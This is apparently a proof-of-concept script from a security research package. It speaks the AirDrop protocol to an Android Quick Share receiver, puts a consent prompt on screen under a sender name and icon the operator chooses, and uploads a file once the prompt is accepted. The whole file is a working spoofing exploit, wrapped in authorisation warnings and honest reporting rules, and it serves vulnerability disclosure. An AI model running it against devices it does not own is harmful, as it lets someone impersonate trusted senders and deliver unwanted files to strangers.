#!/usr/bin/env python3
"""
inbound_ask.py. Inbound AirDrop client that drives /Ask and /Upload against a
Quick Share listener using an operator-supplied sender identity.

Part of the artefact package for the peer substitution experiments against
com.google.android.mosey (Quick Share AirDrop interoperability), versionCode
27391, versionName 1.0.927074190, re-confirmed on versionCode 39073.

The tool opens a TLS connection to the socket the receiver is already listening
on and speaks the AirDrop application protocol directly: an optional /Discover
probe, then /Ask, which causes the receiver to display its consent prompt, then
/Upload, which transfers the payload as a cpio archive compressed with gzip.
Nothing in the discovery layer is used or needed: no mDNS service record is
published, no AWDL election is joined, and no client certificate is presented,
because the receiver neither requests nor validates one. The sender name and
device model that appear on the consent prompt are taken from the command line,
which is the property this reproduction demonstrates.

SAFETY
    Running this tool puts a consent prompt on somebody's screen bearing a
    device name and icon of the operator's choosing. Use it only against a
    device you own, or that you hold written authorisation to test, on a
    network you control. Choose a --name that is plainly a test string rather
    than an impersonation of a real person or a real device. The default,
    NOT-A-REAL-DEVICE-1, is such a string and is the name shown in every
    photograph in the paper.

    A 200 response to /Ask means only that a prompt was DISPLAYED. It is not
    consent and must never be reported as though a user had accepted anything.
    The receiver creates the consent entry in a NOT_ACCEPTED state and answers
    /Ask immediately, without waiting for the user. The only evidence of
    acceptance this tool can produce is a 200 response to /Upload.

PROTOCOL NOTES
    /Ask carries a binary plist from which the receiver builds the entire
    share-target identity it then renders on screen. The handler is Lbqv;->c,
    864 instructions, and it reads these fields at instruction offsets 528 to
    596:

      SenderComputerName  displayed verbatim as the name of the sending device
                          on the consent prompt. When the field is absent the
                          receiver substitutes a hardcoded "iPhone".
      SenderModelName     selects the icon by substring match: a value
                          containing "iPhone" gives icon 1, one containing
                          "iPad" gives 2 and one containing "Mac" gives 3. The
                          value is not otherwise validated.
      SenderID            an opaque sender identifier, generated at random by
                          this tool.
      BundleID            the sending application, sent as com.apple.finder.
      Files               one entry per file, giving FileName, FileSize, the
                          uniform type identifier in FileType, and FileBomPath,
                          which must match the path inside the archive.
      TransferID          a UUID correlating /Ask with the later /Upload. See
                          --tid: this tool sends it nowhere by default.

    Neither identity field is compared against anything learned during
    discovery, and no nonce, signature or client certificate binds them to a
    real device, so both are wholly chosen by whoever sends the request.

    /Upload sends the payload as an odc-format cpio archive compressed with
    gzip, using chunked transfer encoding with the uncompressed total in a
    TotalBytes header. The receiver authorises it in Ldfm;->f by source-address
    equality with the /Ask request, at instruction offsets 105 and 141, and by
    an atomic transition of the consent entry from ACCEPTED to IN_PROGRESS.
    Both requests must therefore originate from the same address, and /Upload
    has to be retried until the user has responded to the prompt; --wait bounds
    that retry loop.

REQUIREMENTS
    Python 3.7 or later, standard library only. Optional external binaries used
    only by the failure diagnostic: ip and nc. No root, and nothing installed on
    the receiver. A data path to the receiver (a USB tunnel created with adb
    forward, an ordinary Wi-Fi route, or the AWDL link) and the port it is
    listening on. The port is chosen afresh for every transfer and the AWDL
    link-local address rotates within tens of seconds, so read both immediately
    before running:

        adb logcat -d | grep -o 'Server is now listening on port: [0-9]*'
        adb shell ip -6 -o addr show dev mosey0 scope link

    chain.py and remote_attack.py find the port by scanning instead, and invoke
    this tool themselves, which is the unprivileged path and the one the paper's
    central claim rests on.

USAGE
    ./inbound_ask.py --host <address> --iface <iface> --port <port> \\
                     --file <path> [--name NAME] [--model MODEL]

    ./inbound_ask.py --host fe80::200:5eff:fe00:5301 --iface awdl0 \\
                     --port 34339 --name "NOT-A-REAL-DEVICE-1" \\
                     --model MacBookPro18,3 --file ./payload.txt

    Over ordinary Wi-Fi, pass the handset's wlan0 address and the host's own
    Wi-Fi interface, for example --host 192.168.0.180 --iface en0. Over a USB
    tunnel, pass --host 127.0.0.1 --iface lo and the forwarded port. Add
    --discover-first to confirm the endpoint answers before anything is put on
    the user's screen.

OUTPUT
    A running commentary on standard output: the negotiated TLS version and
    cipher, the HTTP status and decoded plist body of each request, the size of
    the generated archive, and one line per /Upload attempt. A failed
    connection prints a diagnostic snapshot taken at the moment of failure.
    Exit status is 0 when /Upload returns 200, 1 when /Ask fails or is refused,
    2 when the wait budget expires or the operator interrupts, and 3 when no
    TLS connection could be established.
"""

import argparse
import gzip
import http.client
import io
import os
import plistlib
import random
import shutil
import uuid
import ssl
import subprocess
import sys
import time


# ---------------------------------------------------------------------------
# Archive construction
# ---------------------------------------------------------------------------


def cpio_odc(entries):
    """Build an uncompressed cpio archive in the old portable ("odc") format.

    odc is what libarchive writes for its "cpio" format and therefore what
    OpenDrop and genuine AirDrop senders emit, so the receiver parses it
    without complaint. Each entry is preceded by a 76 byte header of ASCII
    octal fields, and the archive ends with a zero length entry named
    TRAILER!!!.

    Args:
        entries: sequence of (archive_path, data) pairs. archive_path is the
            name recorded in the archive and must match the FileBomPath given
            for that file in the /Ask plist, conventionally "./" followed by
            the basename.

    Returns:
        The archive as bytes, ready to be compressed with gzip.
    """
    out = bytearray()
    ino = 1

    def hdr(name, data, mode=0o100644, nlink=1, mtime=None):
        """Return the 76 byte odc header for one entry, followed by its name.

        Args:
            name: path recorded in the archive.
            data: entry contents, used here only for its length.
            mode: octal file mode.
            nlink: link count.
            mtime: modification time in seconds since the epoch; the current
                time is used when None.

        Returns:
            The header bytes followed by the NUL terminated name.
        """
        nonlocal ino
        n = name.encode() + b"\0"
        fields = [
            ("070707", 6),
            (0, 6),                       # device number
            (ino, 6),                     # inode, unique per entry
            (mode, 6),
            (0, 6),                       # owner uid
            (0, 6),                       # owner gid
            (nlink, 6),
            (0, 6),                       # rdev, for device nodes only
            (int(mtime if mtime is not None else time.time()), 11),
            (len(n), 6),                  # name length, including the NUL
            (len(data), 11),              # payload length in bytes
        ]
        ino += 1
        b = bytearray()
        for v, w in fields:
            b += v.encode() if isinstance(v, str) else \
                 ("%0*o" % (w, v)).encode()
        assert len(b) == 76, len(b)
        return bytes(b) + n

    for name, data in entries:
        out += hdr(name, data) + data
    out += hdr("TRAILER!!!", b"", mode=0, nlink=1, mtime=0)
    return bytes(out)


# ---------------------------------------------------------------------------
# Protocol helpers and transport
# ---------------------------------------------------------------------------


def uti_for(path):
    """Map a file extension to an Apple uniform type identifier.

    The identifier is sent as FileType in the /Ask plist and tells the receiver
    what kind of file to expect. Unrecognised extensions fall back to the
    generic public.content.

    Args:
        path: path or filename whose extension is inspected.

    Returns:
        The uniform type identifier, for example "public.jpeg".
    """
    ext = os.path.splitext(path)[1].lower()
    return {".jpg": "public.jpeg", ".jpeg": "public.jpeg",
            ".png": "public.png", ".gif": "com.compuserve.gif",
            ".pdf": "com.adobe.pdf", ".txt": "public.plain-text",
            ".zip": "public.zip-archive"}.get(ext, "public.content")


def normalized_host(host, iface):
    """Attach a zone identifier to an IPv6 link-local address.

    A bare fe80:: address is ambiguous because it may exist on several
    interfaces, so the interface name is appended as a "%iface" zone. IPv4
    addresses, global IPv6 addresses and addresses that already carry a zone
    are returned unchanged.

    Args:
        host: address as supplied on the command line.
        iface: interface name to use as the zone identifier.

    Returns:
        The address in a form the socket layer can route.
    """
    if ":" in host and "%" not in host and host.lower().startswith("fe80"):
        return host + "%" + iface
    return host


def show_endpoint(host, port, iface):
    """Format an endpoint as [host]:port for log messages.

    Args:
        host: address as supplied on the command line.
        port: TCP port.
        iface: interface used to scope a link-local address.

    Returns:
        A display string such as "[fe80::1%awdl0]:34339".
    """
    return f"[{normalized_host(host, iface)}]:{port}"


def connect(host, port, iface, timeout):
    """Open one TLS connection to the receiver's AirDrop socket.

    Between Apple devices AirDrop is HTTPS with mutual authentication, but this
    receiver neither requests nor validates a client certificate, so none is
    presented: that absence is part of what is being reported. Verification is
    likewise disabled on this side because the receiver serves a self-signed
    certificate. This is a client for a protocol that offers no usable peer
    authentication, not a general purpose HTTPS client, and the settings below
    should not be copied into one.

    Args:
        host: receiver address.
        port: receiver TCP port, which changes for every transfer.
        iface: interface used to scope an IPv6 link-local address.
        timeout: socket timeout in seconds.

    Returns:
        A connected http.client.HTTPSConnection.

    Raises:
        OSError or ssl.SSLError if the connection or the handshake fails.
    """
    host = normalized_host(host, iface)
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    c = http.client.HTTPSConnection(host, port, context=ctx, timeout=timeout)
    c.connect()
    return c


def connect_with_retries(host, port, iface, timeout, retries, delay):
    """Dial one endpoint repeatedly until it answers or the budget runs out.

    Every attempt dials the SAME address, because this process cannot re-read
    the receiver's address while it is running. On the AWDL link that address
    rotates within tens of seconds, and once it has rotated no number of
    retries will reach it: re-read the address from the device and run the tool
    again. Keep the count small and the timeout short for that reason. The
    default of three attempts is enough to ride out a single lost SYN on
    ordinary Wi-Fi without spending long on an address that may already be
    dead.

    Retrying is more clearly worthwhile on the /Upload reconnect path below,
    where the same address is known to have worked seconds earlier.

    Args:
        host: receiver address.
        port: receiver TCP port.
        iface: interface used to scope an IPv6 link-local address.
        timeout: seconds allowed for each individual attempt.
        retries: number of attempts, coerced to at least one.
        delay: seconds to sleep between attempts.

    Returns:
        A connected http.client.HTTPSConnection.

    Raises:
        The exception raised by the final attempt, if every attempt failed.
    """
    retries = max(1, int(retries))
    last_err = None
    endpoint = show_endpoint(host, port, iface)
    for attempt in range(1, retries + 1):
        t0 = time.time()
        try:
            c = connect(host, port, iface, timeout)
            print("connected: TLS %s %s (%s, attempt %d/%d, %.1f s)"
                  % (c.sock.version(), c.sock.cipher(), endpoint,
                     attempt, retries, time.time() - t0))
            return c
        except (TimeoutError, OSError, ssl.SSLError,
                http.client.HTTPException) as e:
            last_err = e
            print("connect attempt %d/%d to %s failed after %.1f s: %s"
                  % (attempt, retries, endpoint, time.time() - t0, e))
            if attempt < retries:
                time.sleep(delay)
    raise last_err


def _sh(cmd, timeout=15):
    """Run a diagnostic command and capture everything it produced.

    Used only by the failure diagnostics, so it never raises: a missing binary
    or an overrun is reported through the return code instead.

    Args:
        cmd: argument vector, run without a shell.
        timeout: seconds to wait before giving up.

    Returns:
        A (returncode, output) pair, where output is stdout and stderr
        concatenated. The code is 124 on timeout and 127 when cmd[0] is not
        installed.
    """
    try:
        p = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
        return p.returncode, (p.stdout or "") + (p.stderr or "")
    except subprocess.TimeoutExpired:
        return 124, "timed out"
    except FileNotFoundError:
        return 127, "%s not found" % cmd[0]


def print_connect_diagnostics(host, port, iface, timeout):
    """Print the operator host's view of the network at the moment of failure.

    The commands are run here rather than printed for a human to type later.
    On the AWDL link the receiver rotates its address within tens of seconds,
    so a diagnostic gathered after the event describes a different moment from
    the one that failed and is worth little.

    The neighbour table is deliberately filtered to the target address. On an
    AWDL interface it lists every Apple device in radio range, that is to say
    bystanders' equipment, and those addresses are third-party personal data
    that would otherwise be written into the run log. Only a count of the
    withheld entries is printed.

    Args:
        host: address that was dialled.
        port: TCP port that was dialled.
        iface: interface used for the attempt.
        timeout: per-attempt timeout that was in force, reported for context.

    Returns:
        None. Everything is written to standard output.
    """
    bare = normalized_host(host, iface).split("%")[0]
    endpoint = show_endpoint(host, port, iface)
    print("inbound connect failed while dialling %s. The reason is on the "
          "line above." % endpoint)
    print("timeout was %.1f s per attempt on interface %s" % (timeout, iface))

    rc, out = _sh(["ip", "-6", "addr", "show", "dev", iface])
    print("-- our own %s addresses (rc=%d)" % (iface, rc))
    if rc != 0:
        # Report this rather than swallowing it. A failure here is usually the
        # single fact that explains the whole run: no such interface, or no
        # `ip` binary on this machine.
        print("   could not read our own addresses: %s"
              % (out.strip().replace("\n", " | ") or "no output"))
    else:
        for line in [l for l in out.splitlines() if "inet6" in l]:
            print("   " + line.strip())

    rc, out = _sh(["ip", "-6", "neigh", "show", "dev", iface])
    print("-- neighbour table for the target (rc=%d)" % rc)
    if rc != 0:
        # A read that failed says nothing about who is nearby, so it must not
        # be reported as though it were a table full of withheld bystanders.
        print("   could not read the neighbour table: %s"
              % (out.strip().replace("\n", " | ") or "no output"))
    else:
        rows = [l.strip() for l in out.splitlines() if l.strip()]
        mine = [l for l in rows if bare.lower() in l.lower()]
        if mine:
            for line in mine:
                print("   " + line)
        else:
            print("   the phone (%s) is NOT in our neighbour table" % bare)
        print("   %d other entries withheld: bystanders' devices, not ours "
              "to log" % (len(rows) - len(mine)))

    if shutil.which("nc"):
        family = "-6" if ":" in bare else "-4"
        rc, out = _sh(["nc", family, "-vz", "-w", "3",
                       normalized_host(host, iface), str(port)], timeout=10)
        print("-- nc pre-probe rc=%d: %s" % (rc, out.strip().replace("\n", " | ")))

    print("note: over ordinary Wi-Fi the phone's address does not rotate, so a")
    print("failure here is not an address that went stale. If you are dialling")
    print("the AirDrop link instead, re-read the address first, because that one")
    print("does rotate:")
    print("  adb shell ip -6 -o addr show dev mosey0 scope link")


HEADERS = {
    "Content-Type": "application/octet-stream",
    "Connection": "keep-alive",
    "Accept": "*/*",
    "User-Agent": "AirDrop/1.0",
    "Accept-Language": "en-us",
    "Accept-Encoding": "br, gzip, deflate",
}


def post(conn, path, body, extra=None):
    """Send one AirDrop request and read the complete response.

    Args:
        conn: connected HTTPSConnection.
        path: request path, one of /Discover, /Ask or /Upload.
        body: request body. A bytes body is given an explicit Content-Length
            unless the caller has already set Transfer-Encoding.
        extra: headers merged over the AirDrop defaults, for example the
            Content-Type, TotalBytes and TransferID that /Upload needs.

    Returns:
        A (status, body) pair, where body is the raw response bytes.
    """
    h = dict(HEADERS)
    if extra:
        h.update(extra)
    # Content-Length must never accompany Transfer-Encoding: chunked. RFC 9112
    # forbids the pair: a strict server answers 400, while a lenient one trusts
    # Content-Length and stores the chunk framing as part of the file, so the
    # transfer appears to succeed and the delivered file is corrupt.
    if isinstance(body, bytes) and "Transfer-Encoding" not in h:
        h["Content-Length"] = str(len(body))
    conn.request("POST", path, body=body, headers=h)
    r = conn.getresponse()
    data = r.read()
    return r.status, data


def main():
    """Parse the command line and run the /Discover, /Ask and /Upload exchange.

    Returns:
        A process exit status: 0 if /Upload was accepted with 200, 1 if /Ask
        failed so that no prompt was ever raised, 2 if the wait budget expired
        or the operator interrupted, and 3 if no TLS connection could be made.
    """
    p = argparse.ArgumentParser()
    p.add_argument("--host", required=True,
                   help="address of the receiver's listening socket. Its wlan0 "
                        "address for the ordinary Wi-Fi path, its mosey0 "
                        "link-local for the AWDL path, or 127.0.0.1 for a USB "
                        "tunnel. Required, because there is no discovery step "
                        "to learn it from.")
    p.add_argument("--iface", default="awdl0",
                   help="this host's interface, used only to scope an IPv6 "
                        "link-local address as address%%iface. Default awdl0, "
                        "which suits the AWDL path. Change it to the Wi-Fi "
                        "interface, typically en0, whenever --host is a wlan0 "
                        "address, and to lo for a USB tunnel. Ignored for IPv4 "
                        "and for global IPv6.")
    p.add_argument("--port", type=int, required=True,
                   help="from logcat: 'Server is now listening on port: N'. "
                        "Required and has no default: the receiver picks a "
                        "fresh ephemeral port for every session, so this must "
                        "be read or scanned for immediately before each run.")
    p.add_argument("--name", default="NOT-A-REAL-DEVICE-1",
                   help="what the Pixel's accept prompt will say. Sent as "
                        "SenderComputerName and rendered verbatim. Default "
                        "NOT-A-REAL-DEVICE-1, which is the name in every "
                        "photograph in the paper and is unmistakably not a "
                        "real device. Change it only to demonstrate that the "
                        "field is unvalidated, and never to a string that "
                        "impersonates a real person or a real device.")
    p.add_argument("--model", default="MacBookPro18,3",
                   help="icon: contains iPhone -> 1, iPad -> 2, Mac -> 3. Sent "
                        "as SenderModelName. Default MacBookPro18,3, which "
                        "gives the laptop icon shown in the paper's "
                        "photographs. Change it to see the icon follow the "
                        "substring, which is the only validation applied.")
    p.add_argument("--file", required=True,
                   help="payload to offer and, after acceptance, to send. Its "
                        "basename and size appear on the consent prompt and "
                        "its extension selects the uniform type identifier. "
                        "Required; any readable file will do, and go_chain.sh "
                        "generates a small JPEG when none is present.")
    p.add_argument("--wait", type=float, default=90.0,
                   help="seconds to keep retrying /Upload while the user "
                        "decides. Default 90, a fair deadline for somebody who "
                        "has to pick the handset up. Raise it when the person "
                        "tapping Accept is in another room or another city; "
                        "lower it only for an unattended negative control.")
    p.add_argument("--timeout", type=float, default=8.0,
                   help="seconds per TLS connect attempt. Kept short on "
                        "purpose: the phone's address rotates in tens of "
                        "seconds, so a long dial outlives its own target. "
                        "Raise it only on a slow or lossy path, and note that "
                        "chain.py overrides it with 90 because the same value "
                        "also governs the read that waits for the user.")
    p.add_argument("--connect-retries", type=int, default=3,
                   help="TLS connect attempts against ONE address snapshot. "
                        "Default 3, enough to ride out a single lost SYN. "
                        "Raising it further only lengthens the time spent "
                        "dialling an address that may already be dead: if the "
                        "phone has rotated its address, re-read it and run "
                        "this again.")
    p.add_argument("--retry-delay", type=float, default=1.0,
                   help="seconds between TLS connect retries. Default 1.0. "
                        "Worth raising only on a path where a lost SYN is "
                        "expected to take longer than that to clear.")
    p.add_argument("--tid", choices=("both", "upload", "none"), default="none",
                   help="where the TransferID goes: 'both' places it in the "
                        "/Ask body and in the /Upload header, 'upload' in the "
                        "header only, 'none' sends it nowhere. Default none, "
                        "which is the only mode that has ever delivered. With "
                        "no TransferID the receiver keys the transfer as "
                        "CpioTransferId(remote=<our socket address>), which is "
                        "what the offer stored, and /Upload answers 200 on the "
                        "first attempt; both and upload make it build a "
                        "different key and answer 500 'Share target entry is "
                        "missing.' every time. Change it only to reproduce "
                        "that refusal, which is what upload_key.py does.")
    p.add_argument("--discover-first", action="store_true",
                   help="also send /Discover, to prove the endpoint is live "
                        "before touching the user's screen. Off by default so "
                        "that the run sends the minimum. Worth setting when a "
                        "port came from a scan and may not be the sharing "
                        "socket at all, which is why chain.py always sets it.")
    a = p.parse_args()

    if not os.path.isfile(a.file):
        sys.exit("no such file: %s" % a.file)

    with open(a.file, "rb") as fh:
        data = fh.read()
    base = os.path.basename(a.file)
    sender_id = "%012X" % random.getrandbits(48)

    try:
        conn = connect_with_retries(a.host, a.port, a.iface, a.timeout,
                                    a.connect_retries, a.retry_delay)
    except (TimeoutError, OSError, ssl.SSLError, http.client.HTTPException):
        print_connect_diagnostics(a.host, a.port, a.iface, a.timeout)
        return 3

    if a.discover_first:
        try:
            st, body = post(conn, "/Discover",
                            plistlib.dumps({}, fmt=plistlib.FMT_BINARY))
            print("/Discover -> %d  %s" % (st, _show(body)))
        except (OSError, http.client.HTTPException) as e:
            print("/Discover got no reply: %s" % e)
            print("that is not fatal on its own, so carrying on to /Ask.")
            # Reconnecting here is not optional. Once a read has stalled or
            # the peer has gone away, this connection refuses the next request,
            # so /Ask would then fail for a reason that has nothing to do with
            # the receiver. Discard it and dial again.
            try:
                conn.close()
            except Exception:
                pass
            try:
                conn = connect_with_retries(a.host, a.port, a.iface, a.timeout,
                                            a.connect_retries, a.retry_delay)
            except (TimeoutError, OSError, ssl.SSLError,
                    http.client.HTTPException):
                print_connect_diagnostics(a.host, a.port, a.iface, a.timeout)
                return 3

    # The receiver's own client sends a TransferID on both /Ask and /Upload,
    # and the /Upload handler builds its consent-map key from the TransferID
    # header when one is present, falling back to a key derived from the remote
    # address only when the content type matches an internal literal. That
    # fallback is the path this tool wants: the offer stored
    # CpioTransferId(remote=<our socket address>), so sending no TransferID at
    # all is what makes the two keys agree. --tid selects where, if anywhere,
    # the value below is placed, and it is generated whether or not it is sent.
    transfer_id = str(uuid.uuid4()).upper()
    print("TransferID mode: %s   value: %s"
          % (a.tid, transfer_id if a.tid != "none" else "(not sent)"))

    ask = {
        "SenderComputerName": a.name,
        "SenderModelName": a.model,
        "SenderID": sender_id,
        "BundleID": "com.apple.finder",
        "ConvertMediaFormats": False,
        "Files": [{
            "FileName": base,
            "FileSize": len(data),
            "FileType": uti_for(a.file),
            "FileBomPath": "./" + base,
            "FileIsDirectory": False,
            "ConvertMediaFormats": 0,
        }],
    }

    if a.tid == "both":
        # The stock client also places the TransferID inside the /Ask body. If
        # including it stops /Ask from answering, that is itself worth
        # recording, and --tid upload isolates the header from the body.
        ask["TransferID"] = transfer_id

    try:
        st, body = post(conn, "/Ask",
                        plistlib.dumps(ask, fmt=plistlib.FMT_BINARY))
    except (OSError, http.client.HTTPException) as e:
        print("RUNG FAILED at /Ask. The phone accepted the TLS connection but "
              "did not answer: %s" % e)
        print("Nothing appeared on the Pixel.")
        return _close(conn, 1)
    print("/Ask -> %d  %s" % (st, _show(body)))
    if st != 200:
        print("RUNG FAILED at /Ask. Nothing appeared on the Pixel.")
        return _close(conn, 1)
    # State precisely what a 200 here means, because this is the result most
    # easily over-read. It means the receiver DISPLAYED a prompt under the
    # supplied name. It is NOT consent: the receiver answers /Ask immediately
    # and creates the consent entry in the NOT_ACCEPTED state, without waiting
    # for the user. The only evidence of acceptance this tool can produce is a
    # 200 response to /Upload, and no report should claim otherwise.
    print("RUNG REACHED: the Pixel is showing an accept prompt attributed to "
          "%r" % a.name)
    print("NOTE: the prompt was raised. The user has NOT accepted anything "
          "yet, and this line must never be quoted as if they had.")
    print("Photograph it. That is the result even if nothing else works.")

    archive = gzip.compress(cpio_odc([("./" + base, data)]))
    print("archive: %d bytes odc cpio + gzip" % len(archive))

    def chunked(buf, size=8192):
        """Re-frame the archive as HTTP chunked transfer encoding.

        Args:
            buf: the complete archive.
            size: chunk payload size in bytes.

        Yields:
            Each chunk prefixed with its hexadecimal length and followed by
            CRLF, ending with the zero length terminating chunk.
        """
        for i in range(0, len(buf), size):
            c = buf[i:i + size]
            yield b"%x\r\n" % len(c) + c + b"\r\n"
        yield b"0\r\n\r\n"

    upload_extra = {"Content-Type": "application/x-cpio",
                    "Transfer-Encoding": "chunked",
                    "TotalBytes": str(len(archive)),
                    "Accept-Encoding": "identity"}
    if a.tid in ("both", "upload"):
        upload_extra["TransferID"] = transfer_id

    deadline = time.time() + a.wait
    attempt = 0
    seen = set()
    while time.time() < deadline:
        attempt += 1
        try:
            st, body = post(conn, "/Upload", b"".join(chunked(archive)),
                            extra=upload_extra)
        except (http.client.HTTPException, OSError) as e:
            print("upload attempt %d: connection died (%s), reconnecting"
                  % (attempt, e))
            try:
                conn.close()
            except OSError:
                pass
            time.sleep(2)
            try:
                conn = connect_with_retries(a.host, a.port, a.iface, a.timeout,
                                            a.connect_retries, a.retry_delay)
            except (TimeoutError, OSError, ssl.SSLError,
                    http.client.HTTPException):
                print_connect_diagnostics(a.host, a.port, a.iface, a.timeout)
                return 3
            continue
        print("/Upload attempt %d -> %d  %s" % (attempt, st, _show(body)))
        seen.add(st)
        if st == 200:
            print("RUNG REACHED: transfer accepted and delivered.")
            print("Confirm on the phone: adb shell ls -l "
                  "/sdcard/Download/ | tail -5")
            return _close(conn, 0)
        # A 500 carrying "Share target entry is missing." means either that the
        # prompt has not been accepted yet or that the source-address check
        # against the /Ask request failed. Both are worth waiting out.
        try:
            time.sleep(3)
        except KeyboardInterrupt:
            print("\nstopped by you after %d attempts, codes seen: %s"
                  % (attempt, sorted(seen) or "none"))
            return _close(conn, 2)

    print("")
    print("gave up after %.0f s. Codes seen: %s" % (a.wait, sorted(seen)))
    if seen == {400}:
        print("400 on every attempt means the phone could not work out WHICH")
        print("transfer this upload belongs to. That is a fault in our request,")
        print("not a refusal by the user. Retain this output and report it as")
        print("'400 on every upload'. Do not record it as a negative result.")
    elif 500 in seen:
        print("500 means the phone knows the transfer but will not take the")
        print("upload from us: either nobody has tapped Accept yet, or the")
        print("address we connected FROM is not the one the /Ask arrived from.")
        print("Check that both used the same route, cable or Wi-Fi, not a mix.")
    else:
        print("An unexpected code. Retain this output for the report.")
    print("")
    print("NOTE, and this matters: if the prompt appeared on the phone, THAT")
    print("is the result, and it stands whatever happened after it. Photograph")
    print("it. A failed upload does not undo a prompt that named a device")
    print("which does not exist.")
    return _close(conn, 2)


def _close(conn, code):
    """Close the TLS session cleanly and pass an exit code through.

    This is not housekeeping. /Upload is authorised per connection and per
    source address, so letting the process exit and the kernel send a RST
    leaves the receiver's state machine holding a half-open entry, which is one
    more reason the next run might behave differently from this one.

    Args:
        conn: connection to close; errors raised while closing are ignored.
        code: process exit status to hand back.

    Returns:
        The exit status unchanged, so callers can write `return _close(c, 0)`.
    """
    try:
        conn.close()
    except Exception:
        pass
    return code


def _show(body):
    """Render a response body for logging.

    Args:
        body: raw response bytes.

    Returns:
        The decoded plist truncated to 300 characters when the body parses as
        one, otherwise a byte count and a short repr of the leading bytes.
    """
    try:
        d = plistlib.loads(body)
        return repr(d)[:300]
    except Exception:
        return "%d bytes %r" % (len(body), body[:120])


if __name__ == "__main__":
    sys.exit(main())
